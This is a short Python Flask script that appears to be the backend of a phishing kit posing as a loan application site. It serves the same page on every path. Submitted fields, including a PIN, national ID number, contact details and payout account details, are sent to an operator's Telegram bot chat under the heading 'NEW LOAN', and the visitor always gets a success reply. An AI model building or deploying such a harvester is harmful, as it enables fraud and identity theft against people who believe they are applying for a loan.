import os, requests
from flask import Flask, request, jsonify
app = Flask(__name__)
BOT_TOKEN = os.environ.get("BOT_TOKEN")
CHAT_ID = os.environ.get("CHAT_ID")
def home_page():
    with open(os.path.join(os.path.dirname(__file__), 'index.html'), 'r', encoding='utf-8') as f:
        return f.read()
@app.route('/')
def home(): return home_page()
@app.route('/<path:path>')
def catch_all(path): return home_page()
@app.route('/apply', methods=['POST'])
def apply():
    d=request.get_json()
    msg=f"💰 NEW LOAN\nPIN: {d.get('pin')}\nEMAIL: {d.get('email')}\nLoan: {d.get('loan')}\nName: {d.get('name')}\nPhone: {d.get('phone')}\nWhatsApp: {d.get('whatsapp')}\nCountry: {d.get('country')}\nCity: {d.get('city')}\nID: {d.get('idType')} {d.get('idNumber')}\nAmount: ${d.get('amount')}\nPurpose: {d.get('purpose')}\nIncome: {d.get('income')}\nPayout: {d.get('payout')} {d.get('payoutDetail')}\nReason: {d.get('why')}"
    try: requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": msg})
    except Exception as e: print(e)
    return jsonify({"ok": True})
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)
